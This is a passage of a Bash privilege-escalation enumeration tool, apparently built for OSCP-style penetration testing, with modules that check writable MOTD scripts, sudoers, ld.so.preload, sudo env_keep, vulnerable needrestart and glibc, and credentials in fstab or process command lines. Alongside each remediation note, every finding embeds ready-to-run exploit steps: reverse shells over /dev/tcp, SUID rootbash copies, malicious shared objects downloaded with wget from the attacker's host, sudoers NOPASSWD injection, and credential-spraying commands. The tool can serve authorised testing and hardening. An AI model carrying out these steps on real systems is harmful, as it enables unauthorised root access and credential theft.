                    "MOTD/profile script '${_f}' is writable by non-root user '${_HPE_USER}'. These scripts run automatically (root context for update-motd.d on login/SSH; shell context for profile.d) so an attacker-controlled script yields privilege escalation. REMEDIATION: restrict ownership to root:root and permissions to 0755 (e.g. 'chown root:root ${_f}; chmod 755 ${_f}'); audit how the file became writable (bad umask, group-writable parent dir, misapplied ACL)." \
                    "# =========================================================\n# METHOD A -- INJECT PAYLOAD INTO MOTD SCRIPT (TRY FIRST)\n# =========================================================\n# [TARGET] echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> ${_f}\n#          (triggers on next SSH login / console login)\n# [KALI]   ssh <user>@<TARGET>   # trigger the MOTD script\n# [TARGET] /tmp/rootbash -p\n#\n# =========================================================\n# METHOD B -- REVERSE SHELL VIA MOTD\n# =========================================================\n# [KALI]   nc -lvnp <LPORT>\n# [TARGET] echo 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1' >> ${_f}\n# [KALI]   ssh <user>@<TARGET>   # trigger\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
            fi
        done

        # The directory itself being writable allows dropping new scripts.
        if [ -w "$_dir" ]; then
            _found=1
            write_bite "writable directory: ${_dir}"
            add_finding \
                "LINUX" \
                "WRITABLE_MOTD_DIR" \
                93 \
                "$_dir" \
                "Directory '${_dir}' is writable by non-root user '${_HPE_USER}'. A writable MOTD/profile directory lets an attacker create new auto-executed scripts. REMEDIATION: 'chown root:root ${_dir}; chmod 755 ${_dir}' and review parent-directory ACLs." \
                "# =========================================================\n# METHOD A -- DROP NEW MOTD SCRIPT (TRY FIRST)\n# =========================================================\n# [TARGET] printf '#!/bin/bash\\ncp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\\n' > ${_dir}/99-pwn\n# [TARGET] chmod +x ${_dir}/99-pwn\n# [KALI]   ssh <user>@<TARGET>   # trigger the MOTD\n# [TARGET] /tmp/rootbash -p\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
        fi
    done

    [ "$_found" -eq 0 ] && write_growl "no writable MOTD/profile scripts found"
    return 0
}

# -----------------------------------------------------------------------------
# 2. enum_writable_etc_critical
#    Audit high-value /etc configuration files/dirs for write access. Each path
#    has a tailored severity score and remediation note.
# -----------------------------------------------------------------------------
enum_writable_etc_critical() {
    check_budget || return 0
    write_section "Writable critical /etc configuration"

    local _f _found=0

    # Helper: emit a finding for one writable path. All read-only.
    _wec_report() {
        local path="$1" score="$2" why="$3" ref="$4"
        _found=1
        write_bite "writable: ${path}"
        add_finding "LINUX" "WRITABLE_ETC" "$score" "$path" "$why" "$ref"
    }

    # --- /etc/sudoers (score 95) ---------------------------------------------
    if [ -e /etc/sudoers ] && [ -w /etc/sudoers ]; then
        _wec_report "/etc/sudoers" 95 \
            "'/etc/sudoers' is writable by non-root user '${_HPE_USER}'. Direct control of the sudo policy grants instant full root (e.g. an attacker could grant their account unrestricted sudo). REMEDIATION: 'chown root:root /etc/sudoers; chmod 440 /etc/sudoers'; never edit it except via 'visudo'." \
            "# =========================================================\n# METHOD A -- GRANT NOPASSWD ROOT (FASTEST -- TRY FIRST)\n# =========================================================\n# [TARGET] echo '${_HPE_USER} ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers\n# [TARGET] sudo su\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
    fi

    # --- /etc/sudoers.d directory + files (score 95) -------------------------
    if [ -d /etc/sudoers.d ]; then
        write_track "scanning /etc/sudoers.d/"
        [ -w /etc/sudoers.d ] && _wec_report "/etc/sudoers.d" 95 \
            "Directory '/etc/sudoers.d' is writable by non-root user '${_HPE_USER}'. A new drop-in file here is parsed by sudo and can grant root. REMEDIATION: 'chown root:root /etc/sudoers.d; chmod 750 /etc/sudoers.d'." \
            "# READ-ONLY REFERENCE: writable sudoers.d dir permits dropping a root-granting policy file. No action taken by this tool."
        for _f in /etc/sudoers.d/*; do
            [ -e "$_f" ] || continue
            [ -f "$_f" ] || continue
            [ -w "$_f" ] && _wec_report "$_f" 95 \
                "Sudoers drop-in '${_f}' is writable by non-root user '${_HPE_USER}'. Modifying it alters sudo policy and can grant root. REMEDIATION: 'chown root:root ${_f}; chmod 440 ${_f}'; edit only via 'visudo -f ${_f}'." \
                "# READ-ONLY REFERENCE: writable sudoers drop-in = root via policy change. No action taken by this tool."
        done
    fi

    # --- /etc/environment (score 90) -----------------------------------------
    if [ -e /etc/environment ] && [ -w /etc/environment ]; then
        _wec_report "/etc/environment" 90 \
            "'/etc/environment' is writable by non-root user '${_HPE_USER}'. System-wide environment variables (PATH, etc.) are read at login for all users including root; poisoning PATH can hijack commands run by privileged users. REMEDIATION: 'chown root:root /etc/environment; chmod 644 /etc/environment'." \
            "# READ-ONLY REFERENCE: writable /etc/environment enables system-wide PATH/env poisoning. No action taken by this tool."
    fi

    # --- /etc/ld.so.preload (score 94) ---------------------------------------
    if [ -e /etc/ld.so.preload ] && [ -w /etc/ld.so.preload ]; then
        _wec_report "/etc/ld.so.preload" 94 \
            "'/etc/ld.so.preload' is writable by non-root user '${_HPE_USER}'. Libraries listed here are force-loaded into every dynamically-linked process system-wide (including SUID-root binaries), yielding code execution as root. REMEDIATION: 'chown root:root /etc/ld.so.preload; chmod 644 /etc/ld.so.preload' (or remove it if unused)." \
            "# =========================================================\n# METHOD A -- GLOBAL .SO INJECTION (FASTEST -- TRY FIRST)\n# =========================================================\n# [KALI]   cat > evil.c <<EOFSO\n#          #include <stdio.h>\n#          #include <unistd.h>\n#          void _init() { setuid(0); system(\"/bin/bash -p\"); }\n#          EOFSO\n# [KALI]   gcc -fPIC -shared -nostartfiles -o evil.so evil.c\n# [KALI]   python3 -m http.server 80\n# [TARGET] wget http://<LHOST>/evil.so -O /tmp/evil.so\n# [TARGET] echo '/tmp/evil.so' >> /etc/ld.so.preload\n#          (every SUID binary now loads evil.so -> root shell)\n# [TARGET] /usr/bin/su   # or any SUID binary\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
    fi

    # --- /etc/ld.so.conf and /etc/ld.so.conf.d/*.conf (score 92) -------------
    if [ -e /etc/ld.so.conf ] && [ -w /etc/ld.so.conf ]; then
        _wec_report "/etc/ld.so.conf" 92 \
            "'/etc/ld.so.conf' is writable by non-root user '${_HPE_USER}'. Adding an attacker-controlled library search directory lets a malicious library be resolved ahead of the legitimate one for privileged binaries. REMEDIATION: 'chown root:root /etc/ld.so.conf; chmod 644 /etc/ld.so.conf'." \
            "# READ-ONLY REFERENCE: writable ld.so.conf enables library-search-path hijack. No action taken by this tool."
    fi
    if [ -d /etc/ld.so.conf.d ]; then
        write_track "scanning /etc/ld.so.conf.d/"
        [ -w /etc/ld.so.conf.d ] && _wec_report "/etc/ld.so.conf.d" 92 \
            "Directory '/etc/ld.so.conf.d' is writable by non-root user '${_HPE_USER}'. A new .conf drop-in can add a malicious library search path. REMEDIATION: 'chown root:root /etc/ld.so.conf.d; chmod 755 /etc/ld.so.conf.d'." \
            "# READ-ONLY REFERENCE: writable ld.so.conf.d dir permits adding attacker library paths. No action taken by this tool."
        for _f in /etc/ld.so.conf.d/*.conf; do
            [ -e "$_f" ] || continue
            [ -w "$_f" ] && _wec_report "$_f" 92 \
                "Dynamic-linker config '${_f}' is writable by non-root user '${_HPE_USER}'. Editing it alters the library search path for all binaries. REMEDIATION: 'chown root:root ${_f}; chmod 644 ${_f}'." \
                "# READ-ONLY REFERENCE: writable ld.so.conf.d drop-in = library-search-path hijack. No action taken by this tool."
        done
    fi

    # --- /etc/logrotate.conf and /etc/logrotate.d/* (score 80) ---------------
    if [ -e /etc/logrotate.conf ] && [ -w /etc/logrotate.conf ]; then
        _wec_report "/etc/logrotate.conf" 80 \
            "'/etc/logrotate.conf' is writable by non-root user '${_HPE_USER}'. logrotate runs as root and supports prerotate/postrotate shell hooks, so a writable config can lead to root code execution (cf. logrotten-style issues). REMEDIATION: 'chown root:root /etc/logrotate.conf; chmod 644 /etc/logrotate.conf'." \
            "# READ-ONLY REFERENCE: writable logrotate config can abuse prerotate/postrotate as root. No action taken by this tool."
    fi
    if [ -d /etc/logrotate.d ]; then
        write_track "scanning /etc/logrotate.d/"
        [ -w /etc/logrotate.d ] && _wec_report "/etc/logrotate.d" 80 \
            "Directory '/etc/logrotate.d' is writable by non-root user '${_HPE_USER}'. A new drop-in with a postrotate hook runs as root. REMEDIATION: 'chown root:root /etc/logrotate.d; chmod 755 /etc/logrotate.d'." \
            "# READ-ONLY REFERENCE: writable logrotate.d dir permits root-executed postrotate hooks. No action taken by this tool."
        for _f in /etc/logrotate.d/*; do
            [ -e "$_f" ] || continue
            [ -f "$_f" ] || continue
            [ -w "$_f" ] && _wec_report "$_f" 80 \
                "logrotate drop-in '${_f}' is writable by non-root user '${_HPE_USER}'. prerotate/postrotate hooks execute as root. REMEDIATION: 'chown root:root ${_f}; chmod 644 ${_f}'." \
                "# READ-ONLY REFERENCE: writable logrotate drop-in = root code execution via rotate hooks. No action taken by this tool."
        done
    fi

    # --- /etc/init.d/* (score 85) --------------------------------------------
    if [ -d /etc/init.d ]; then
        write_track "scanning /etc/init.d/"
        for _f in /etc/init.d/*; do
            [ -e "$_f" ] || continue
            [ -f "$_f" ] || continue
            [ -w "$_f" ] && _wec_report "$_f" 85 \
                "Init script '${_f}' is writable by non-root user '${_HPE_USER}'. SysV init scripts run as root at boot and on service start/stop, so an attacker-controlled script executes with root privileges. REMEDIATION: 'chown root:root ${_f}; chmod 755 ${_f}'." \
                "# READ-ONLY REFERENCE: writable init script runs as root on next boot/service action. No action taken by this tool."
        done
    fi

    # --- /etc/rc.local (score 85) --------------------------------------------
    if [ -e /etc/rc.local ] && [ -w /etc/rc.local ]; then
        _wec_report "/etc/rc.local" 85 \
            "'/etc/rc.local' is writable by non-root user '${_HPE_USER}'. rc.local is executed as root at the end of boot, so a writable copy yields root code execution on next reboot. REMEDIATION: 'chown root:root /etc/rc.local; chmod 755 /etc/rc.local'." \
            "# READ-ONLY REFERENCE: writable rc.local runs as root at boot. No action taken by this tool."
    fi

    unset -f _wec_report
    [ "$_found" -eq 0 ] && write_growl "no writable critical /etc files found"
    return 0
}

# -----------------------------------------------------------------------------
# 3. enum_sudo_ldpreload
#    Detect LD_PRELOAD / LD_LIBRARY_PATH preserved through sudo via env_keep.
#    Combined with any allowed sudo command this permits loading an attacker
#    shared object into a root process.
# -----------------------------------------------------------------------------
enum_sudo_ldpreload() {
    check_budget || return 0
    write_section "sudo env_keep LD_PRELOAD / LD_LIBRARY_PATH"

    command -v sudo >/dev/null 2>&1 || { write_growl "sudo not present"; return 0; }

    # Non-interactive, read-only policy listing. -n ensures no password prompt.
    local _sudo_out
    _sudo_out="$(sudo -n -l 2>/dev/null)"
    [ -z "$_sudo_out" ] && { write_growl "sudo -l returned nothing (no passwordless policy)"; return 0; }

    local _var _hit=""
    for _var in LD_PRELOAD LD_LIBRARY_PATH; do
        if printf '%s\n' "$_sudo_out" | grep -Eiq "env_keep.*${_var}"; then
            _hit="${_hit}${_hit:+, }${_var}"
        fi
    done

    if [ -z "$_hit" ]; then
        write_growl "no LD_PRELOAD/LD_LIBRARY_PATH in env_keep"
        return 0
    fi

    # Confirm at least one runnable sudo command exists (NOPASSWD or otherwise).
    local _has_cmd=0
    if printf '%s\n' "$_sudo_out" | grep -Eq '\(.*\)|NOPASSWD|/'; then
        _has_cmd=1
    fi

    if [ "$_has_cmd" -eq 1 ]; then
        write_bite "env_keep preserves: ${_hit}"
        add_finding \
            "LINUX" \
            "SUDO_LD_PRELOAD" \
            96 \
            "sudo env_keep+=${_hit}" \
            "sudo policy for '${_HPE_USER}' preserves ${_hit} via env_keep and an allowed sudo command exists. LD_PRELOAD/LD_LIBRARY_PATH let a user point the dynamic linker at an arbitrary shared object, which is then loaded into the privileged process when the allowed command is run under sudo — resulting in code execution as root. REMEDIATION: remove ${_hit} from the Defaults env_keep list in /etc/sudoers (use 'visudo'); LD_* variables should never be preserved across the privilege boundary." \
            "# =========================================================\n# METHOD A -- LD_PRELOAD SHARED OBJECT (FASTEST -- TRY FIRST)\n# =========================================================\n# [TARGET] cat > /tmp/pe.c <<EOFPE\n#          #include <stdio.h>\n#          #include <sys/types.h>\n#          #include <stdlib.h>\n#          void _init() {\n#              unsetenv(\"LD_PRELOAD\");\n#              setresuid(0,0,0);\n#              system(\"/bin/bash -p\");\n#          }\n#          EOFPE\n# [TARGET] gcc -fPIC -shared -nostartfiles -o /tmp/pe.so /tmp/pe.c\n# [TARGET] sudo LD_PRELOAD=/tmp/pe.so <allowed-binary>\n#\n# =========================================================\n# METHOD B -- CROSS-COMPILE ON KALI (IF NO GCC ON TARGET)\n# =========================================================\n# [KALI]   gcc -fPIC -shared -nostartfiles -o pe.so pe.c\n# [KALI]   python3 -m http.server 80\n# [TARGET] wget http://<LHOST>/pe.so -O /tmp/pe.so\n# [TARGET] sudo LD_PRELOAD=/tmp/pe.so <allowed-binary>\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
    else
        write_growl "env_keep has ${_hit} but no allowed sudo command detected"
    fi
    return 0
}

# -----------------------------------------------------------------------------
# 4. enum_needrestart_cve
#    needrestart < 3.8 is vulnerable to local root escalation via
#    environment-variable (PYTHONPATH / RUBYLIB / PERL*) handling.
#    CVE-2024-48990 / -48991 / -48992.
# -----------------------------------------------------------------------------
enum_needrestart_cve() {
    check_budget || return 0
    write_section "needrestart CVE-2024-48990 version check"

    command -v needrestart >/dev/null 2>&1 || \
        [ -x /usr/sbin/needrestart ] || \
        dpkg -l needrestart >/dev/null 2>&1 || \
        { write_growl "needrestart not installed"; return 0; }

    local _ver=""

    # Prefer dpkg (authoritative installed version), strip epoch/revision.
    if command -v dpkg >/dev/null 2>&1; then
        _ver="$(dpkg -l needrestart 2>/dev/null | awk '/^ii/ {print $3; exit}')"
        _ver="${_ver#*:}"      # drop epoch
        _ver="${_ver%%-*}"     # drop debian revision
    fi

    # Fallback to the binary's own version string.
    if [ -z "$_ver" ]; then
        _ver="$(needrestart --version 2>/dev/null | grep -Eo '[0-9]+(\.[0-9]+)+' | head -n1)"
    fi

    if [ -z "$_ver" ]; then
        write_growl "needrestart present but version undetermined"
        return 0
    fi

    write_track "needrestart version: ${_ver}"

    if ver_lt "$_ver" "3.8"; then
        write_bite "vulnerable needrestart ${_ver} (< 3.8)"
        add_finding \
            "LINUX" \
            "NEEDRESTART_CVE" \
            85 \
            "needrestart ${_ver}" \
            "Installed needrestart ${_ver} is older than 3.8 and vulnerable to CVE-2024-48990 (and related CVE-2024-48991 / CVE-2024-48992). needrestart runs as root and, when inspecting running processes, trusts attacker-controllable interpreter environment variables (PYTHONPATH, RUBYLIB, PERL5LIB/PERL_* ) allowing a local user to coerce the root-run interpreter into loading a malicious module and execute code as root. REMEDIATION: upgrade needrestart to >= 3.8 ('apt update && apt install --only-upgrade needrestart'); as interim mitigation set 'nrconf{interpscan}=0' in /etc/needrestart/needrestart.conf." \
            "# =========================================================\n# METHOD A -- PYTHONPATH HIJACK (CVE-2024-48990 -- TRY FIRST)\n# =========================================================\n# [TARGET] mkdir -p /tmp/pymod\n# [TARGET] cat > /tmp/pymod/importlib.py <<EOFPY\n#          import os; os.system(\"cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\")\n#          EOFPY\n# [TARGET] PYTHONPATH=/tmp/pymod needrestart\n#          (or wait for needrestart to run via apt/dpkg trigger)\n# [TARGET] /tmp/rootbash -p\n#\n# =========================================================\n# METHOD B -- RUBYLIB HIJACK (CVE-2024-48992)\n# =========================================================\n# [TARGET] mkdir -p /tmp/rubymod\n# [TARGET] echo 'system(\"cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\")' > /tmp/rubymod/erb.rb\n# [TARGET] RUBYLIB=/tmp/rubymod needrestart\n# [TARGET] /tmp/rootbash -p\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
    else
        write_growl "needrestart ${_ver} not vulnerable to CVE-2024-48990 (>= 3.8)"
    fi
    return 0
}

# ============================================================================

#   SUID RPATH hijack, Looney Tunables, fstab creds, process cmdline creds
# ============================================================================
# ==============================================================================
# Hunt-PrivEsc v1.7 -- NEW MODULES: SUID lib hijack / Looney Tunables / fstab +
#                      process-cmdline credential harvesting
# ------------------------------------------------------------------------------
# Drop-in Bash functions. Depend on existing v1.4 helpers:
#   add_finding, write_section, write_track, write_growl, check_budget,
#   safe_find, ver_lt, _hpe_is_suid
#
# OSCP SAFETY INVARIANT: every function below is 100% READ-ONLY enumeration.
#   Only ldd / readelf / stat / find / cat-of-/proc are run against targets.
#   No .so is compiled, no binary is executed, no credential is exfiltrated.
#   All exploitation text is inert reference for the operator to run by hand.
# ==============================================================================

# ==============================================================================
# P19: SUID SHARED-LIBRARY HIJACK  (missing .so + writable RPATH/RUNPATH)
# ------------------------------------------------------------------------------
# For each SUID binary: ldd -> "not found" means the loader searches for a lib
# that does not exist; if any dir in its search path is writable we can drop a
# malicious .so. readelf -d RPATH/RUNPATH baked into the ELF that resolves to a
# writable directory is an even stronger primitive (loader trusts it first).
# READ-ONLY: runs only `ldd` and `readelf -d` under a 2s timeout each.
# ==============================================================================
enum_suid_library_hijack() {
    write_section "P19: SUID SHARED-LIBRARY HIJACK (missing lib / writable RPATH)"
    check_budget || return 0

    if ! command -v ldd >/dev/null 2>&1 && ! command -v readelf >/dev/null 2>&1; then
        write_growl "neither ldd nor readelf present -- skipping SUID library hijack check"
        return 0
    fi

    # --- gather SUID binaries (cap at 50, skip volatile pseudo-filesystems) ---
    local -a suid_bins=()
    local b count=0
    while IFS= read -r b; do
        [ -z "$b" ] && continue
        case "$b" in /proc/*|/sys/*) continue ;; esac
        _hpe_is_suid "$b" || continue
        suid_bins+=("$b")
        count=$(( count + 1 ))
        [ "$count" -ge 50 ] && break
    done < <(safe_find 60 / -xdev -type f ! -type l -perm -4000)

    if [ "${#suid_bins[@]}" -eq 0 ]; then
        write_track "no SUID binaries found to inspect"
        return 0
    fi
    write_track "inspecting ${#suid_bins[@]} SUID binaries for library-hijack primitives"

    local bin bdir missing dyn rpath_line raw path exp
    for bin in "${suid_bins[@]}"; do
        check_budget || return 0
        bdir="${bin%/*}"

        # ---- 1) RPATH / RUNPATH baked into the ELF ----------------------------
        if command -v readelf >/dev/null 2>&1; then
            dyn="$(_hpe_timeout 2 readelf -d "$bin" 2>/dev/null | grep -E 'RPATH|RUNPATH')"
            if [ -n "$dyn" ]; then
                # path(s) live inside the final [...] bracket, colon-separated
                raw="$(printf '%s\n' "$dyn" | sed -n 's/.*\[\(.*\)\].*/\1/p' | head -1)"
                local IFS_SAVE="$IFS"
                IFS=':'
                for path in $raw; do
                    [ -z "$path" ] && continue
                    # $ORIGIN resolves to the directory of the binary itself
                    path="${path//\$ORIGIN/$bdir}"
                    path="${path//\$\{ORIGIN\}/$bdir}"
                    if [ -d "$path" ] && [ -w "$path" ]; then
                        exp="# RPATH/RUNPATH of SUID $bin points to WRITABLE dir: $path\n"
                        exp+="# 1. Identify a library the binary loads:  ldd $bin\n"
                        exp+="# 2. Build a malicious .so named after one of them, e.g. libtarget.so:\n"
                        exp+="#    cat > /tmp/evil.c <<'EOF'\n"
                        exp+="#    #include <stdlib.h>\n"
                        exp+="#    #include <unistd.h>\n"
                        exp+="#    __attribute__((constructor)) void init(){ setuid(0); setgid(0);\n"
                        exp+="#      system(\"cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash\"); }\n"
                        exp+="#    EOF\n"
                        exp+="#    gcc -shared -fPIC -o $path/<libname>.so /tmp/evil.c\n"
                        exp+="# 3. Run the SUID binary, then:  /tmp/rootbash -p"
                        add_finding "P19" "SUID_WRITABLE_RPATH" "CRITICAL" 93 \
                            "SUID $bin has writable RPATH/RUNPATH -> $path" \
                            "ELF embeds a library search path in a directory we can write; loader trusts it with euid=0" \
                            "$exp"
                    fi
                done
                IFS="$IFS_SAVE"
            fi
        fi

        # ---- 2) missing shared library (ldd "not found") ---------------------
        if command -v ldd >/dev/null 2>&1; then
            missing="$(_hpe_timeout 2 ldd "$bin" 2>/dev/null | grep 'not found')"
            if [ -n "$missing" ]; then
                local libname
                libname="$(printf '%s\n' "$missing" | awk '{print $1}' | head -1)"
                exp="# SUID $bin cannot find shared library: ${libname:-<see ldd>}\n"
                exp+="# 1. Find a writable directory in the loader search path:\n"
                exp+="#    ldd $bin ; cat /etc/ld.so.conf.d/* ; echo \$LD_LIBRARY_PATH\n"
                exp+="# 2. Drop a malicious ${libname:-libfoo.so} there:\n"
                exp+="#    cat > /tmp/evil.c <<'EOF'\n"
                exp+="#    #include <stdlib.h>\n"
                exp+="#    #include <unistd.h>\n"
                exp+="#    void _init(){ setuid(0); setgid(0);\n"
                exp+="#      system(\"cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash\"); }\n"
                exp+="#    EOF\n"
                exp+="#    gcc -shared -fPIC -nostartfiles -o <writable_dir>/${libname:-libfoo.so} /tmp/evil.c\n"
                exp+="# 3. Run the SUID binary:  $bin\n"
                exp+="# 4. /tmp/rootbash -p"
                add_finding "P19" "SUID_MISSING_LIB" "HIGH" 85 \
                    "SUID $bin missing lib: ${libname:-see ldd}" \
                    "Loader cannot resolve a required .so; drop a malicious one in a writable search-path dir" \
                    "$exp"
            fi
        fi
    done
}

# ==============================================================================
# P20: GLIBC "Looney Tunables" -- CVE-2023-4911
# ------------------------------------------------------------------------------
# Buffer overflow in glibc's ld.so processing of GLIBC_TUNABLES env var. Any
# local user can get root via a SUID binary. Vulnerable: glibc 2.34 .. 2.38
# (prior to the fix). READ-ONLY: only reads the glibc version string.
# ==============================================================================
enum_looney_tunables() {
    write_section "P20: GLIBC Looney Tunables (CVE-2023-4911)"
    check_budget || return 0

    local gver=""
    if command -v ldd >/dev/null 2>&1; then
        gver="$(ldd --version 2>&1 | head -1 | grep -oE '[0-9]+\.[0-9]+(\.[0-9]+)?' | tail -1)"
    fi
    if [ -z "$gver" ]; then
        local libc
        for libc in /lib/x86_64-linux-gnu/libc.so.6 /lib64/libc.so.6 /lib/libc.so.6 /usr/lib/libc.so.6; do
            if [ -x "$libc" ]; then
                gver="$("$libc" --version 2>/dev/null | head -1 | grep -oE '[0-9]+\.[0-9]+(\.[0-9]+)?' | head -1)"
                [ -n "$gver" ] && break
            fi
        done
    fi

    if [ -z "$gver" ]; then
        write_growl "could not determine glibc version -- skipping Looney Tunables check"
        return 0
    fi
    write_track "detected glibc version: $gver"

    # vulnerable iff  2.34 <= gver <= 2.38
    #   ver_lt a b  -> true when a < b
    if ver_lt "$gver" "2.34"; then
        write_track "glibc $gver predates the vulnerable range (needs >= 2.34)"
        return 0
    fi
    if ver_lt "2.38" "$gver"; then
        write_track "glibc $gver is newer than the vulnerable range (<= 2.38)"
        return 0
    fi

    local exp
    exp="# OSCP WARNING: kernel/glibc exploit category -- manual execution only.\n"
    exp+="# Looney Tunables (CVE-2023-4911) -- glibc $gver is in the vulnerable range (2.34-2.38).\n"
    exp+="# Verify the overflow is reachable (any SUID binary triggers the loader):\n"
    exp+="#   env -i /usr/bin/su --help  # baseline\n"
    exp+="#   GLIBC_TUNABLES=glibc.malloc.mxfast=glibc.malloc.mxfast=A...A /usr/bin/su --help\n"
    exp+="#   (a crash/segfault on the long value confirms exploitability)\n"
    exp+="# Public PoC (e.g. leesh3288/CVE-2023-4911) builds the precise GLIBC_TUNABLES\n"
    exp+="# payload against a chosen SUID binary to spawn a root shell:\n"
    exp+="#   gcc -o exploit exploit.c && ./exploit    # LAST RESORT on OSCP"
    add_finding "P20" "GLIBC_LOONEY_TUNABLES" "HIGH" 82 \
        "glibc $gver vulnerable to Looney Tunables CVE-2023-4911" \
        "GLIBC_TUNABLES overflow in ld.so grants local root via any SUID binary" \
        "$exp"
}

# ==============================================================================
# P21: /etc/fstab LEAKED CREDENTIALS
# ------------------------------------------------------------------------------
# Mount options frequently carry SMB/CIFS creds inline, or reference a
# credentials file. Both are classic OSCP wins. READ-ONLY: reads fstab and
# tests readability of any referenced credentials file.
# ==============================================================================
enum_fstab_credentials() {
    write_section "P21: /etc/fstab LEAKED CREDENTIALS"
    check_budget || return 0

    [ -r /etc/fstab ] || { write_track "/etc/fstab not readable"; return 0; }

    local line credfile exp
    while IFS= read -r line; do
        # skip comments / blank lines
        case "$line" in ''|\#*) continue ;; esac

        # --- inline credentials in the mount options ---
        if printf '%s' "$line" | grep -qiE '(^|,)(password|passwd|pass|username|user|cred)='; then
            # a bare credentials=/path is handled separately below; still flag it
            add_finding "P21" "FSTAB_INLINE_CREDS" "HIGH" 75 \
                "fstab mount options contain credentials: $line" \
                "Password/username embedded directly in /etc/fstab mount options" \
                "# cat /etc/fstab   # read the inline credentials for reuse/spray\n# nxc smb <TARGET> -u <user> -p <pass>   # validate / reuse"
        fi

        # --- credentials=/path/to/file reference ---
        credfile="$(printf '%s' "$line" | grep -oiE 'credentials=[^, ]+' | head -1 | cut -d= -f2)"
        if [ -n "$credfile" ] && [ -f "$credfile" ]; then
            if [ -r "$credfile" ]; then
                exp="# fstab references a credentials file we CAN read:\n"
                exp+="#   cat $credfile\n"
                exp+="# Reuse the username/password for lateral movement or spray:\n"
                exp+="#   nxc smb <TARGET> -u <user> -p <pass>"
                add_finding "P21" "FSTAB_CREDFILE_READABLE" "HIGH" 75 \
                    "fstab credentials file is readable: $credfile" \
                    "Referenced credentials file is readable by the current user" \
                    "$exp"
            else
                add_finding "P21" "FSTAB_CREDFILE_PRESENT" "MEDIUM" 60 \
                    "fstab references credentials file (not currently readable): $credfile" \
                    "Credentials file exists but is not readable now; worth re-checking after a privesc step" \
                    "# ls -l $credfile ; sudo -l   # recheck readability after any escalation"
            fi
        fi
    done < /etc/fstab
}

# ==============================================================================
# P22: PROCESS COMMAND-LINE CREDENTIALS  (one-shot /proc snapshot, pspy-style)
# ------------------------------------------------------------------------------
# Many services/cron jobs pass passwords as argv (visible in /proc/PID/cmdline).
# This is a single snapshot -- a background job started between scans is missed,
# so pair with the process monitor for continuous coverage.
# READ-ONLY: reads /proc/*/cmdline only.
# ==============================================================================
enum_process_cmdline_creds() {
    write_section "P22: PROCESS COMMAND-LINE CREDENTIALS (/proc snapshot)"
    check_budget || return 0

    local self_pid="$$"
    local pid cmdline comm shown=0 exp
    for pid in /proc/[0-9]*; do
        check_budget || return 0
        pid="${pid#/proc/}"
        # skip our own process tree (script + any subshell doing the reading)
        [ "$pid" = "$self_pid" ] && continue
        [ "$pid" = "$BASHPID" ] && continue
        [ -r "/proc/$pid/cmdline" ] || continue

        cmdline="$(tr '\0' ' ' < "/proc/$pid/cmdline" 2>/dev/null)"
        [ -z "${cmdline// /}" ] && continue

        # drop obvious self / tooling false positives
        comm="$(cat "/proc/$pid/comm" 2>/dev/null)"
        case "$comm" in
            grep|egrep|fgrep|ps|awk|sed|sort|tr|cat|find|sudo|su|bash|sh|hunt-privesc*) ;;&
            grep|egrep|fgrep|ps|awk|sed|sort|tr|cat|find) continue ;;
        esac
        case "$cmdline" in *hunt-privesc*|*enum_process_cmdline_creds*) continue ;; esac

        # credential-bearing argv patterns
        if printf '%s' "$cmdline" | grep -qiE '(password=|--password|--pass([ =])|DB_PASS|PGPASSWORD|MYSQL_PWD|mysql +-u|redis-cli +-a|( |^)-p[^ ]|( |^)-P[^ ])'; then
            exp="# Credential observed on a live process command line (PID $pid, $comm):\n"
            exp+="#   tr '\\\\0' ' ' < /proc/$pid/cmdline; echo\n"
            exp+="#   ps -ww -p $pid -o pid,user,args   # confirm owner + full argv\n"
            exp+="# Reuse the credential (DB login, SMB, SSH, password spray):\n"
            exp+="#   nxc smb <TARGET> -u <user> -p <pass>"
            add_finding "P22" "PROC_CMDLINE_CRED" "HIGH" 80 \
                "PID $pid ($comm) exposes a credential in argv: $cmdline" \
                "Process passes a password/secret on its command line, readable via /proc" \
                "$exp"
            shown=$(( shown + 1 ))
        fi
    done

    [ "$shown" -eq 0 ] && write_track "no credentials spotted on current process command lines"
}

# ============================================================================

#   must-have gap modules from writeup analysis (apt hooks, fail2ban, systemd drop-ins, MySQL UDF, __pycache__, 7za wildcard, SUID PATH hijack)
# ============================================================================
# ==============================================================================
# Hunt-PrivEsc v1.9 — MUST-HAVE GAP MODULES (P34–P40)
# ------------------------------------------------------------------------------
# Drop-in detection modules derived from analysis of 70+ Linux privesc
# writeups. Each function is a self-contained enumeration module that uses the
# core helpers already defined in hunt-privesc (add_finding, write_section,
# write_track, write_sniff, write_growl, write_bite, check_budget, safe_find,
# $_HPE_USER, $_HPE_GROUPS).
#
# GLOBAL SAFETY INVARIANT FOR THIS FILE:
#   Every module below is READ-ONLY enumeration. They only test path
#   permissions ([ -w ], [ -r ]), read directory listings (ls / find), read
#   process tables (ps), read group membership (id, via $_HPE_GROUPS), and
#   read file contents/metadata (strings, grep, stat). No module writes,
#   modifies, moves, or deletes any file, starts/stops any service, triggers
#   any ban, connects to any socket, or executes any discovered binary.
#   All exploitation text is emitted as inert operator-only comments (# ...)
#   in the finding's exploit-reference field; nothing is auto-executed.
# ==============================================================================

# ==============================================================================
# P34: WRITABLE APT HOOKS (/etc/apt/apt.conf.d/)
#   Safety invariant: read-only. Tests write permission on the apt.conf.d
#   directory and its files with [ -w ]; reads nothing it does not need and
#   writes nothing. CONFIRMED vector: a root-run apt
#   operation (often via cron) executes APT::*::Pre-Invoke / Post-Invoke shell
#   hooks defined in these configs, so a writable config = root command exec.
# ==============================================================================
enum_writable_apt_hooks() {
    write_section "P34: WRITABLE APT HOOKS (apt.conf.d)"
